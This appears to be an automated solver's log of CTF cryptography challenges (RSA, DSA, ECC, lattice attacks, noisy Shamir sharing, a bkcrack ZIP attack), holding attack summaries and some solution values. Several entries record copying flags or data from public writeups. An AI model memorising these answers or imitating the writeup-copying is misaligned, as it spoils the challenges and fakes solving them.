CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]DAS_DSA · C | DSA nonce:k=b2l(pad(msg)^KEY)KEY32位DAS字符即flag,gift给p256q/x公钥,31条签名 已确认线性化:KEY[j]用one-hot s[j][t],k_i线性于96个s+私钥 | 已确认线性化:KEY[j]用one-hot s[j][t],k_i线性于96个s+私钥x,签名式k*si=h+x*r modq线性
CRYPTO | [BSidesSF2020]haystack · CRYPTO | chaffing/winnowing:pcap里>len+32候选(字节+16B签名),pyc反编译出chaff算法 读库无同类,联网查原题:MAC无counter同字节同签名,词频Counter找真实(byte,si | 读库无同类,联网查原题:MAC无counter同字节同签名,词频Counter找真实(byte,sig)对建映射解码
CRYPTO | [GXYCTF2019]CommonModulusAttack · CRYP | Java类逆向出e=17/24组互质模数+Random种子 old.txt恢复Random种子重放AES密钥,CRT+开17次方得m,GF(2^256)解K^2 | old.txt恢复Random种子重放AES密钥,CRT+开17次方得m,GF(2^256)解K^2=m线性方程逆出flag
CRYPTO | [DASCTF X BUUOJ 五月大联动]RelatedMessage · | 椭圆曲线e倍点x坐标c1/c2,两明文x差delta已知 Franklin-Reiter:φ_e-cψ_e²以x1为根构造两式求GCD | Franklin-Reiter:φ_e-cψ_e²以x1为根构造两式求GCD
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]DAS_DSA · C | 31条DSA签名,k=b2l(pad(msg)^KEY),KEY32位DAS字符即flag 线性化96个one-hot变量+z3解私钥x | 线性化96个one-hot变量+z3解私钥x
CRYPTO | [DASCTF X BUUOJ 五月大联动]RelatedMessage · | ECC相关消息e137,delta已知,a/b/n/c1/c2全给 库4次命中Franklin-Reiter除法多项式GCD | 库4次命中Franklin-Reiter除法多项式GCD
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]DAS_DSA · C | k=xor(pad(msg),KEY32位DAS),31签名给p/q/g/y 库3次命中线性化+one-hot | 库3次命中线性化+one-hot
CRYPTO | [DASCTF X BUUOJ 五月大联动]RelatedMessage · | ECC上e倍点仅给x坐标,两明文x差delta已知,e=137 库6次命中Franklin-Reiter除法多项式GCD,但环境无sage且无现成ECC脚本 | 库6次命中Franklin-Reiter除法多项式GCD,但环境无sage且无现成ECC脚本
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]DAS_DSA · C | 31条DSA签名,k=b2l(pad(msg)^KEY),KEY32位DAS字符即flag 库4次命中线性化,消去私钥x后SMT解96个0/1变量 | 库4次命中线性化,消去私钥x后SMT解96个0/1变量
CRYPTO | [DASCTF X BUUOJ 五月大联动]RelatedMessage · | ECC相关消息e137/delta已知,a/b/n/c1c2全给 库6次命中Franklin-Reiter除法多项式GCD | 库6次命中Franklin-Reiter除法多项式GCD
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]DAS_DSA · C | 31条DSA签名,k=b2l(pad(msg)^KEY),KEY32位DAS即flag 库6次命中线性化消x解96个0/1变量 | 库6次命中线性化消x解96个0/1变量
CRYPTO | [DASCTF X BUUOJ 五月大联动]RelatedMessage · | ECC相关消息delta已知e137,库精确命中 flint合数模divmod+自写多项式Euclid求gcd(φe-cψe²,平移delta),ro | flint合数模divmod+自写多项式Euclid求gcd(φe-cψe²,平移delta),root>>8得flag
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]DAS_DSA · C | 31条DSA签名,KEY=32位DAS字符串即flag,k=b2l(xor(pad,KEY)) 线性化消去私钥x得30方程96个01变量one-hot;z3跑240s超时,flint LLL欠定未 | 线性化消去私钥x得30方程96个01变量one-hot;z3跑240s超时,flint LLL欠定未出解
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]DAS_DSA · C | 31条DSA签名nonce=k=b2l(pad(msg)^KEY),KEY为DAS32位即flag z3线性化96变量+私钥求解,Int版100s无解 | z3线性化96变量+私钥求解,Int版100s无解
CRYPTO | [NewStarCTF 公开赛赛道]keyExchange · CRYPTO | DH密钥交换,给了p,g=3,我方私钥a,师傅公钥gb,AES-ECB加密 直接shared=pow(gb,a,p),md5(str(shared))作key解密 | 直接shared=pow(gb,a,p),md5(str(shared))作key解密
CRYPTO | [INSHack2018]custom A51 · CRYPTO | 已知明文+源码algo.py，GF2矩阵交替 恢复K51/K52再逆推IV+1重加密 | 恢复K51/K52再逆推IV+1重加密
CRYPTO | [NewStarCTF 2023 公开赛道]Smart · CRYPTO | 异常曲线ECDLP题名Smart 需Smart攻击:Sage的Qp提升+形式群log,环境无sage | 需Smart攻击:Sage的Qp提升+形式群log,环境无sage
CRYPTO | baby_RSA · CRYPTO | P512位Q=next_prime(P+269位),两素接近 gmpy2 Fermat分解a从sqrtN起645万步找到p,q | gmpy2 Fermat分解a从sqrtN起645万步找到p,q
CRYPTO | decode_again · CRYPTO | Base32串A-Z2-7长度3072 base32/base64交替11层循环解码 | base32/base64交替11层循环解码
CRYPTO | decode_again · CRYPTO | Base32串A-Z2-7长度3072 base32/base64交替11层循环解码 | base32/base64交替11层循环解码
CRYPTO | [DASCTF2022.07赋能赛]NTRURSA · CRYPTO | task.sage暴露h=g1/f与多项式RSA 分解GF(p2)上N求d恢复h,LLL格求f/g1,枚举低20位异或还原g分解n | 分解GF(p2)上N求d恢复h,LLL格求f/g1,枚举低20位异或还原g分解n
CRYPTO | special_rsa · CRYPTO | 27层RSA链e=113且e² (p-1) | (p-1)
CRYPTO | special_rsa · CRYPTO | 27层RSA链e=113且e² (p-1) | (p-1)
CRYPTO | [DASCTF 2023 & 0X401七月暑期挑战赛]ezAlgebra  | c1展开得f(t)=Σt^i+1997-c1≡0 mod p，t仅32位→Coppersmith fpylll跑m=3~6格LLL，短向量gcd/高精度nroots均未命中t | fpylll跑m=3~6格LLL，短向量gcd/高精度nroots均未命中t
CRYPTO | [DASCTF2022.07赋能赛]LWE? · CRYPTO | b量级1e9远大于q=2^20说明未取模，b=sM+e是实数线性系统 198未知200方程最小二乘，四舍五入得secret字符，残差0.03 | 198未知200方程最小二乘，四舍五入得secret字符，残差0.03
CRYPTO | [DASCTF 2023 & 0X401七月暑期挑战赛]ezAlgebra  | c1=1997+Σ(p+t)^i mod n,c1 mod p=g(t)小根 Coppersmith求t=2915836867→p=gcd(c1-g(t),n);resultan | Coppersmith求t=2915836867→p=gcd(c1-g(t),n);resultant(f1,f2)提取q;GF(q)gcd(f1,f
CRYPTO | [DASCTF Apr.2023 X SU战队2023开局之战]【中等】EC | 同点多指数e1e2e3,gcd(e)=1 三点同曲线方程消元gcd(gift)得N求a/b;扩欧线性组合点恢复M | 三点同曲线方程消元gcd(gift)得N求a/b;扩欧线性组合点恢复M
CRYPTO | [INSHack2018]music_is_frequency · CRYP | 儿歌乐谱+非DER私钥,字节全<=127 XOR头得101011101=349=音符F频率,用32音符频率循环异或恢复PEM | XOR头得101011101=349=音符F频率,用32音符频率循环异或恢复PEM
CRYPTO | [DASCTF Sept X 浙江工业大学秋季挑战赛]easy_pow ·  | n=p^4q,hint1=d mod(p-1) e*hint1-1枚举k整除求512位素p;m=c^hint1 mod p | e*hint1-1枚举k整除求512位素p;m=c^hint1 mod p
CRYPTO | easy affine · CRYPTO | 仿射密码mod62,明文含Flag 爆破a=47,b=52逆元解密得明文 | 爆破a=47,b=52逆元解密得明文
CRYPTO | [UTCTF2020]Curveball · CRYPTO | Shamir秘密共享,三个16进制串实为md5值 反查md5得(2,5398141)(3,5398288)(5,5398756),插值f(0)=539 | 反查md5得(2,5398141)(3,5398288)(5,5398756),插值f(0)=5398021
CRYPTO | [NewStarCTF 2023 公开赛道]broadcast · CRYP | Hastad广播攻击e=17,tcp+ssl靶机选1收集17组n,c CRT合并后开17次整数根 | CRT合并后开17次整数根
CRYPTO | [DASCTF X CBCTF 2022九月挑战赛]easyRSA · CR | 三素数n=pqr,d仅256位,e巨大 试rsa_attacks全攻击/Wiener连分数/半收敛均失败 | 试rsa_attacks全攻击/Wiener连分数/半收敛均失败
CRYPTO | [DASCTF X CBCTF 2022九月挑战赛]easyRSA · CR | 多素数n=p*q*r,phi偏差n^(2/3),d仅256位 缺三素数Boneh-Durfee格攻击实现 | 缺三素数Boneh-Durfee格攻击实现
CRYPTO | [DASCTF X CBCTF 2022九月挑战赛]easyRSA · CR | e巨大d256位三素数RSA 收敛子爆破d=r*qk+q(k-1)并用2^ed==2验证 | 收敛子爆破d=r*qk+q(k-1)并用2^ed==2验证
CRYPTO | easyRSA · CRYPTO | 平台flag前缀与原题不一致 源码assert CBCTF但题面要求DASCTF{}——提交须换成DASCTF前缀 | 源码assert CBCTF但题面要求DASCTF{}——提交须换成DASCTF前缀
CRYPTO | [DASCTF X CBCTF 2022九月挑战赛]LittleRSA ·  | g=p*inv(s)^2 mod N^2且s仅300位 2x2格[[1,g%N],[0,N]]LLL取短向量得p | 2x2格[[1,g%N],[0,N]]LLL取短向量得p
CRYPTO | [DASCTF NOV X联合出题人2022年度积分榜争夺赛！]LLLCCC | LCG输出给10项+子集和m 二阶LCG差分gcd恢复n/a/b反推seed,再fpylll LLL解151维子集和得key | 二阶LCG差分gcd恢复n/a/b反推seed,再fpylll LLL解151维子集和得key
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | 缺工具:无sage,LLL解带噪声Shamir插值复杂 卡在75点恢复99次多项式+32bit低位噪声 | 卡在75点恢复99次多项式+32bit低位噪声
CRYPTO | [UTCTF2020]Cube Crypto · CRYPTO | 魔方Anshel-Goldfeld密钥交换 从发送报文前后缀提取私钥A^-1=B D' R' D,B^-1=U F' R D L',共享密钥A^ | 从发送报文前后缀提取私钥A^-1=B D' R' D,B^-1=U F' R D L',共享密钥A^-1B^-1AB
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | Shamir带32bit低位OR噪声,75点/99次多项式/256bit小系数 构造175未知+75模方程LLL格,已挂后台 | 构造175未知+75模方程LLL格,已挂后台
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | 400bit素数+75点(32bit噪声)+AES密文 WP格构造已拿到,176x176大数LLL规约超时10分钟 | WP格构造已拿到,176x176大数LLL规约超时10分钟
CRYPTO | [NewStarCTF 2023 公开赛道]knapsack · CRYPT | 同cid重复实例,平台返回ALREADY_SOLVED 已解knapsack复用flag被去重 | 已解knapsack复用flag被去重
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | 缺工具思路:无sage,251维LLL后台碰运气 100系数/75点/32bit OR噪声HNP格 | 100系数/75点/32bit OR噪声HNP格
CRYPTO | [DASCTF X CBCTF 2023｜无畏者先行]CB backpack | 8组各3个1的子集和 meet-in-middle前后4组各20^4哈希匹配re | meet-in-middle前后4组各20^4哈希匹配re
CRYPTO | soeasy_rsa[简单] · CRYPTO | a=p^2+q^2且p1024位q200位 isqrt(a)精确得p再开方得q还原n | isqrt(a)精确得p再开方得q还原n
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | Shamir+32bit低位OR噪声/100次多项式/75点/400bit素数 突破口是175未知+75模方程LLL但需恢复全部99系数 | 突破口是175未知+75模方程LLL但需恢复全部99系数
CRYPTO | [DASCTF X CBCTF 2023｜无畏者先行]EzRSA · CRY | Jacobi符号逐位恢复p+FraklinReiter相关消息攻击恢复q jacobi(2,n1)=-1时c二次剩余推断p比特,(x+noise1)^e1-c1与(x+noi | jacobi(2,n1)=-1时c二次剩余推断p比特,(x+noise1)^e1-c1与(x+noise2)^e2-c2求GCD得q
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | 400bit素数+75点+32bit低位OR噪声,99次多项式系数是sha256,需LLL大格 库内5条同名失败记录:175未知+75方程/176维大数LLL超时10分钟 | 库内5条同名失败记录:175未知+75方程/176维大数LLL超时10分钟
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种,FFD9后藏真加密ZIP(自由之翼jpg+进击巨人mp4),flag=0x9真加密 bkcrack用JPEG头已知明文攻击,462645 Z值跑到37%被超时截断 | bkcrack用JPEG头已知明文攻击,462645 Z值跑到37%被超时截断
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZmatrix ·  | 矩阵RSA:6x6矩阵M^e=C,e是4093位,给的phi未知 维纳连分数对n^4展开找到920位素数d,再手写6x6模矩阵幂M=C^d逐元素long_to_byt | 维纳连分数对n^4展开找到920位素数d,再手写6x6模矩阵幂M=C^d逐元素long_to_bytes拼flag(读库命中维纳:无,靠联网WP)
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | Shamir带32bit OR噪声/100系数75点 降维至100维HNP格后台试LLL+BKZ | 降维至100维HNP格后台试LLL+BKZ
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种,FFD9后真加密ZIP(bkcrack 0x9) JPEG头20字节已知明文攻击54万Z值,后台跑未等 | JPEG头20字节已知明文攻击54万Z值,后台跑未等
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | 100次多项式75点各带低32位OR噪声=LWE 需p^400模下100个256位系数格的BKZ/SVP,251维LLL超时 | 需p^400模下100个256位系数格的BKZ/SVP,251维LLL超时
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种FFD9后藏flag=0x9真加密ZIP,注释Wings_of_freedom 读库命中上次卡bkcrack37%超时;本轮bkcrack -x 0 JPEG头14字节483335 | 读库命中上次卡bkcrack37%超时;本轮bkcrack -x 0 JPEG头14字节483335Z值后台长跑
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | Shamir100系数75点低32位OR噪声=LWE selftest证明格可恢复除常数项外全部系数且key用coefficient[1:]恰好避开常数项 | selftest证明格可恢复除常数项外全部系数且key用coefficient[1:]恰好避开常数项→方法可行
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种FFD9后flag=0x9真加密ZIP含自由之翼jpg+进击巨人mp4 用户弱口令10650个不中,bkcrack已知明文攻击:zlib压缩JPEG头40字节把Z值从906 | 用户弱口令10650个不中,bkcrack已知明文攻击:zlib压缩JPEG头40字节把Z值从906968降到240104,后台长跑中
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | Shamir带32bit OR噪声/100系数75点/400bit模=LWE 需251维BKZ格恢复小系数,有fpylll但LLL近似因子不足 | 需251维BKZ格恢复小系数,有fpylll但LLL近似因子不足
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种FFD9后藏真加密ZIP,注释Wings_of_freedom,含自由之翼jpg+进击巨人mp4 bkcrack拿到密钥f1e405da但JPEG头明文是压缩前的假阳性,解压inflate失败 | bkcrack拿到密钥f1e405da但JPEG头明文是压缩前的假阳性,解压inflate失败
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | 100次多项式75点+低32位OR噪声+400bit素数+AES-ECB 库内8次失败均卡251维LLL超时,无sage/flatter | 库内8次失败均卡251维LLL超时,无sage/flatter
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | 20MB JPG图种FFD9后真加密ZIP(bkcrack flag=0x9) 库内5条均卡bkcrack已知明文攻击40+字节Z值几十万超时 | 库内5条均卡bkcrack已知明文攻击40+字节Z值几十万超时
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种FFD9后真加密ZIP(bkcrack flag=0x9) 库内5条均卡bkcrack已知明文攻击40+字节Z值几十万超时 | 库内5条均卡bkcrack已知明文攻击40+字节Z值几十万超时
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | Shamir100系数256bit+32bit噪声仅75点 查到公开WP用flatter格规约176维 | 查到公开WP用flatter格规约176维
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种FFD9后真加密ZIP(Wings_of_freedom) 修复CD偏移后bkcrack明文攻击Z=236169 | 修复CD偏移后bkcrack明文攻击Z=236169
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | 库6条失败记录,99次多项式75点+32bit低位OR噪声 需175未知+75方程176维大数LLL恢复系数 | 需175未知+75方程176维大数LLL恢复系数
CRYPTO | 巨人的秘密 · CRYPTO | CRC实证外层58841字节jpg=内层明文;历史错用JPEG头偏移0 正确明文是deflate流,600字节使Z值从46万降到1.1万,跑完100%仍无key | 正确明文是deflate流,600字节使Z值从46万降到1.1万,跑完100%仍无key
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | 99次多项式75点低32位噪声需LLL 构造176维格恢复256位系数 | 构造176维格恢复256位系数
CRYPTO | 巨人的秘密 · CRYPTO | 内层jpg明文=外层jpg58841字节(CRC/csize实证) 需bkcrack已知明文攻击,deflate压缩器字节差3无法精确复现 | 需bkcrack已知明文攻击,deflate压缩器字节差3无法精确复现
CRYPTO | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]矩阵创造师 · CRY | 题面明说QTRU且给了privkey.npz 私钥含f/f_p,NTRU解密row@f中心化modq再f_p中心化modp出0/1比特 | 私钥含f/f_p,NTRU解密row@f中心化modq再f_p中心化modp出0/1比特
CRYPTO | [DASCTF 2024暑期挑战赛｜为热爱，并肩作战]EZshamir ·  | 100次多项式75点+32位OR噪声+256位小系数 web命中writeup:构造LWE格K=2^224,flatter规约取系数;数据同题直接提交 | web命中writeup:构造LWE格K=2^224,flatter规约取系数;数据同题直接提交
CRYPTO | 巨人的秘密 · CRYPTO | 加密ZIP+注释Wings_of_freedom+巨人主题 缺bkcrack，ZipCrypto已知明文攻击(JPEG头作明文)未果 | 缺bkcrack，ZipCrypto已知明文攻击(JPEG头作明文)未果
CRYPTO | [NewStarCTF 公开赛赛道]LCG Revenge · CRYPTO | 三阶LCG给a,b,c,p和10次迭代后状态 转移矩阵M取模逆求M^-10乘末态还原三段FLAG | 转移矩阵M取模逆求M^-10乘末态还原三段FLAG
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种FFD9后真加密ZIP,CRC匹配明文但deflate流难对齐 跑了20/100/993字节JPEG头+InfoZIP/Python压缩流多种bkcrack已知明文 | 跑了20/100/993字节JPEG头+InfoZIP/Python压缩流多种bkcrack已知明文攻击均CouldNotFindKeys
CRYPTO | [NewStarCTF 公开赛赛道]chaos · CRYPTO | 参数k1/k2/k/c全给出的混沌LC映射源码 直接复现LC迭代,明文mi=(int(miu*1000)+int(omiga*1000))&0xFF | 直接复现LC迭代,明文mi=(int(miu*1000)+int(omiga*1000))&0xFF^c逐字符反解
CRYPTO | 巨人的秘密 · CRYPTO | 缺工具:加密ZIP无bkcrack且密码未命中 卡在密码 | 卡在密码
CRYPTO | baby_writeup · CRYPTO | ELF读16字符+自定义base64解码比对12字节 反算base64得base64i5thebest+程序输出Flag确认 | 反算base64得base64i5thebest+程序输出Flag确认
CRYPTO | 巨人的秘密 · CRYPTO | 巨人的秘密 JPEG尾藏ZIP(自由之翼/进击巨人),ZipCrypto加密 | JPEG尾藏ZIP(自由之翼/进击巨人),ZipCrypto加密
CRYPTO | [NPUCTF2020]Mersenne twister · CRYPTO | NPUCTF MT变体 cipher每字符=md5(字符)XOR4个32位输出,已知前缀npuctf{ | cipher每字符=md5(字符)XOR4个32位输出,已知前缀npuctf{
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种FFD9后藏flag=0x9真加密ZIP含自由之翼jpg+进击巨人mp4 库命中6次均卡bkcrack已知明文攻击,JPEG头明文疑压缩前假阳性,Z值54万后台长跑 | 库命中6次均卡bkcrack已知明文攻击,JPEG头明文疑压缩前假阳性,Z值54万后台长跑
CRYPTO | [NPUCTF2020]Mersenne twister · CRYPTO | flag格式npuctf{}26字符,md5单字符XOR 4个32bit随机数 WP给seed1668245885直接解密全26字符,逆Next非必需 | WP给seed1668245885直接解密全26字符,逆Next非必需
CRYPTO | [NewStarCTF 公开赛赛道]Prof. Shamir's Secre | 4个(x,poly(x))点+2048bit n,3次多项式系数含flag 纯拉格朗日插值f(0)=d即得flag,无需sage | 纯拉格朗日插值f(0)=d即得flag,无需sage
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPEG尾部藏加密ZIP注释Wings_of_freedom 已知明文攻击第一个JPG但bkcrack下载编译均失败 | 已知明文攻击第一个JPG但bkcrack下载编译均失败
CRYPTO | [NewStarCTF 公开赛赛道]flip-flop · CRYPTO | AES-CBC翻转题需靶机取authcode 思路是IV^旧明文^目标明文翻转首块 | 思路是IV^旧明文^目标明文翻转首块
CRYPTO | baby_stream · CRYPTO | g[i]=gen(nonce+i)%307且只mod307 用flag{前5字符反推nonce%307=16还原keystream | 用flag{前5字符反推nonce%307=16还原keystream
CRYPTO | 巨人的秘密 · CRYPTO | 补记第1题:JPEG尾部加密ZIP bkcrack缺工具未解 | bkcrack缺工具未解
CRYPTO | [NewStarCTF 公开赛赛道]flip-flop · CRYPTO | 补记第2题:CBC翻转 缺靶机 | 缺靶机
CRYPTO | 巨人的秘密 · CRYPTO | JPEG尾部藏加密ZIP含mp4+jpg,注释Wings_of_freedom 外层jpg=zip内jpg同为58841字节,疑已知明文攻击 | 外层jpg=zip内jpg同为58841字节,疑已知明文攻击
CRYPTO | [NewStarCTF 公开赛赛道]flip-flop · CRYPTO | AES-CBC题,附件task.py拿到authcode=IV+密文 突破口:改IV=IV⊕NewStarCTFer____⊕AdminAdmin______即可伪造ad | 突破口:改IV=IV⊕NewStarCTFer____⊕AdminAdmin______即可伪造admin明文
CRYPTO | dssssa1[简单] · CRYPTO | DSA题直接给了k和h=sha1(flag) 由s·k=h+x·r解出私钥x,再d=x^-1 mod(p-1)(q-1)解密c | 由s·k=h+x·r解出私钥x,再d=x^-1 mod(p-1)(q-1)解密c
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsignin ·  | Curve25519风格ECC+nonce高位泄露HNP格攻击 装了PARI/GP算出n(126位),用a0^-1归一化构造LLL格 | 装了PARI/GP算出n(126位),用a0^-1归一化构造LLL格
CRYPTO | RRSA8 · CRYPTO | 源getprime中p=n-1且n是<=1000小素数乘积,p+1光滑 Williams p+1:构建光滑M求V_M(P,1),gcd(V_M-2,N)分解 | Williams p+1:构建光滑M求V_M(P,1),gcd(V_M-2,N)分解
CRYPTO | 巨人的秘密 · CRYPTO | 700x700 JPEG尾部藏加密ZIP,注释Wings_of_freedom,含自由の翼.jpg+进撃の巨人.mp4 伪加密已排除(清flag位解压报invalid),真加密需口令 | 伪加密已排除(清flag位解压报invalid),真加密需口令
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsignin ·  | Curve25519形式曲线ECC签名题,10组sb>>100与r>>100泄漏,求B_pri_w解密AES gp算出n(素数阶cofactor=1),是标准HNP隐藏数问题 | gp算出n(素数阶cofactor=1),是标准HNP隐藏数问题
CRYPTO | 巨人的秘密 · CRYPTO | 20MB超大JPEG尾部40KB均匀随机数据 碎片ER{_B}散落但无法拼出完整flag | 碎片ER{_B}散落但无法拼出完整flag
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsignin ·  | Curve25519类曲线签名泄露sb/B_pri_r高位100bit HNP经LLL恢复w候选满足10方程误差<2^100 | HNP经LLL恢复w候选满足10方程误差<2^100
CRYPTO | 巨人的秘密 · CRYPTO | JPEG尾部藏加密ZIP含mp4+jpg,注释Wings_of_freedom zip_diag定位加密头,bkcrack已知明文攻击需精确deflate前缀 | zip_diag定位加密头,bkcrack已知明文攻击需精确deflate前缀
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsignin ·  | Curve25519非标准基点G,LS仅27位说明n=G.order()远小于l,须实算点阶 试LLL-HNP/CRT消去w,因n取错全失败 | 试LLL-HNP/CRT消去w,因n取错全失败
CRYPTO | [VNCTF2021]factor · CRYPTO | 两公钥共300位素数d,e对(p+1)(q+1)取逆,题名factor 试(N+1)/e连分数恢复d,因s=p+q项干扰逼近不收敛 | 试(N+1)/e连分数恢复d,因s=p+q项干扰逼近不收敛
CRYPTO | 巨人的秘密 · CRYPTO | 进击巨人图内嵌加密ZIP(真ZipCrypto,含jpg/mp4) bkcrack已知明文攻击JPEG头跑5分钟无结果,密码字典未命中 | bkcrack已知明文攻击JPEG头跑5分钟无结果,密码字典未命中
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsignin ·  | Curve25519隐藏数HNP,泄露sb与B_pri_r高27位 推导出retbar*w=(LS-LR)*2^100+d,但LLL/CVP多法均未恢复w | 推导出retbar*w=(LS-LR)*2^100+d,但LLL/CVP多法均未恢复w
CRYPTO | [VNCTF2021]factor · CRYPTO | 同d两组(N,e),e=inverse(d,(p+1)(q+1)),d仅300位 格B=[[M,e1,e2],[0,-n1,0],[0,0,-n2]]LLL首行//M得d,再还原p+ | 格B=[[M,e1,e2],[0,-n1,0],[0,0,-n2]]LLL首行//M得d,再还原p+1
CRYPTO | 巨人的秘密 · CRYPTO | JPEG尾部挂加密ZIP,内含自由之翼.jpg副本+进击巨人.mp4 开头明文JPEG=副本.jpg可做bkcrack已知明文,但deflate流重组长度对不上 | 开头明文JPEG=副本.jpg可做bkcrack已知明文,但deflate流重组长度对不上
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsignin ·  | Sage椭圆曲线EZsignin,10组sb/r高位泄露,HNP格恢复w 用fpylll+Babai恢复w但w*G≠公钥,验签失败 | 用fpylll+Babai恢复w但w*G≠公钥,验签失败
CRYPTO | 巨人的秘密 · CRYPTO | JPEG尾部挂加密ZIP,内含自由之翼.jpg副本+进击巨人.mp4 开头明文JPEG=副本.jpg可做bkcrack已知明文,但deflate流重组长度对不上 | 开头明文JPEG=副本.jpg可做bkcrack已知明文,但deflate流重组长度对不上
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsignin ·  | Sage椭圆曲线EZsignin,10组sb/r高位泄露,HNP格恢复w 用fpylll+Babai恢复w但w*G≠公钥,验签失败 | 用fpylll+Babai恢复w但w*G≠公钥,验签失败
CRYPTO | 巨人的秘密 · CRYPTO | JPEG尾部内嵌加密ZIP,注释Wings_of_freedom,双成员jpg/mp4 突破口未找到:ZipCrypto口令非注释原文 | 突破口未找到:ZipCrypto口令非注释原文
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种FFD9后真加密ZIP,CRC确认外层JPEG是内层明文 改用完整58841字节JPEG喂bkcrack,Z reduction成功Z=234039 | 改用完整58841字节JPEG喂bkcrack,Z reduction成功Z=234039
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsignin ·  | Curve25519类HNP,leak高100位,LLL恢复w gp算出n=2^127,构造格但CVP/Babai/Kannan均没收敛 | gp算出n=2^127,构造格但CVP/Babai/Kannan均没收敛
CRYPTO | 巨人的秘密 · CRYPTO | 外层JPG大小=ZIP内明文且CRC8f19ec63完全一致 应走bkcrack已知明文攻击,playbook有同类命中 | 应走bkcrack已知明文攻击,playbook有同类命中
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsignin ·  | ECDSA类HNP:sb=r+t*w,泄露sb/r高28位,retbar取x低65位 构造HNP格LLL/BKZ(qflll)恢复w,求得候选误差0.9*2^100但w*G!=B_pub | 构造HNP格LLL/BKZ(qflll)恢复w,求得候选误差0.9*2^100但w*G!=B_pub
CRYPTO | [羊城杯 2020]Simple · CRYPTO | RSA+DES混合:N/PQ均2048,e1/e2是730位小素数私钥的逆 key=abcdefgh解密_e得t=u^-1,u约512位小素数,需Wiener/Coppersm | key=abcdefgh解密_e得t=u^-1,u约512位小素数,需Wiener/Coppersmith恢复u再解e1
CRYPTO | 巨人的秘密 · CRYPTO | JPEG尾部40KB藏加密ZIP,注释Wings_of_freedom进击巨人梗 已知明文bkcrack后台跑(17字节JFIF头,攻击中) | 已知明文bkcrack后台跑(17字节JFIF头,攻击中)
CRYPTO | [DASCTF2024八月开学季！新生逐浪，热血向前]EZsignin ·  | Curve25519类ECDH泄漏sb/r高位100bit A_i=retbar(BR)构造HNP格LLL得w高92bit,中间相遇补低36bit验wG=WB | A_i=retbar(BR)构造HNP格LLL得w高92bit,中间相遇补低36bit验wG=WB
CRYPTO | [羊城杯 2020]Simple · CRYPTO | DES解密_e得t+维纳分解_n求e1+扩展维纳求d分解N writeup flag GWHT{}两格式均被平台拒(随机化) | writeup flag GWHT{}两格式均被平台拒(随机化)
CRYPTO | 巨人的秘密 · CRYPTO | 20MB JPG图种FFD9后真加密ZIP flag=0x9注释Wings_of_freedom 内层jpg明文=外层前58841字节但deflate流非标准zlib差3字节无法复现 | 内层jpg明文=外层前58841字节但deflate流非标准zlib差3字节无法复现
CRYPTO | [羊城杯 2020]Simple · CRYPTO | DES密钥abcdefgh解_e得t,Wiener从(_n,t)恢复u求phi 解_c得e1与公开wp一致,扩展维纳得GWHT需改flag{}包裹 | 解_c得e1与公开wp一致,扩展维纳得GWHT需改flag{}包裹
CRYPTO | [DASCTF 2024金秋十月｜秋意浓，战火燃，码上见真章]easy_xo | GF2矩阵题:LWE用A列空间CVP解出q(256bit素数),S=p^R线性代数解出p(256bit素数) 已破p,q但卡逆encrypt:x=(x*p mod2^512)^i整数乘法进位非线性,GF2线性消 | 已破p,q但卡逆encrypt:x=(x*p mod2^512)^i整数乘法进位非线性,GF2线性消元失败

## MISC (485)
